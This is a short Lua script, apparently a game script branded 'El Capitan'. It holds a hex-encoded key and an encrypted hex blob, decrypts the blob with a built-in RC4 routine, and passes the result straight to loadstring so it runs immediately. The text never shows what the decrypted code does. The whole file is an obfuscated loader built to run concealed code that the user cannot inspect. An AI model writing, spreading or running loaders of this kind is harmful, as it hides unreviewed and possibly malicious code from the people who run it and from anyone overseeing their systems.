--[[ ⚓ El Capitan on top ]]
local k="b716155b98f912a1f74f48afae9c8a6c0687b9cf48b50a85fae4c5328ffdd69e"
local d="2c2291cd1d4f71e641e2eb104c3830174b99d0b6086faa3e8b7929f486fe27b63a835cf467e449e47eb7035b404965560c638683bcbd96129532874f085736ea734643d9fb6b87e7548f2715eedbece376c5c347ee4f2db48ff60b6155d414ce336d08356fa77ab37e667c45ed5bfd83d0e359dccca2b9f8d967cc0d7805c4f0cdb8bdafa9247414d78b8bbcea45c587486e65496cd132a5875057e49e51bd2aeb6262f65a3fac4289f98cf96d7213a77aa40ae898dc8de6771749697a070db95de01b67a8ffd8760a7e7ba9ea2261cbafdd0569f9f6a88a1041d49219ebb97f32afeca813bb824cdb313e86b7d4a95e2b1d48357748a7087ca3661333d8124294fd9ba8003bcfc7318b1f85007ddf7a8b41e9735cdbf145ac03bb3c4cd21dbadb674c4cd01ecf5329a51273343a2e0bf1e934c91a3349ff107ccbcad565f656b4e163b80304f553571456179d80900eeed4145c7c2ea36765e5748b7307037f3e349e44d567d9b2673222569da1ac81b88f2b35250eb7daa9ec8b6736ed936e6ce3f8e602c1b2d7f89aa3f5ff38abda23604c9f27f72ca0d6bc8bb00d257fe2fdc6fa68c2957c6973ad06088819f507f4d4bac76caf8d9341146d9c41b003cba69095e1c2793f435bb3ff358e390a438102962ca1d301190cb8aaecfa85213ef626e1"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
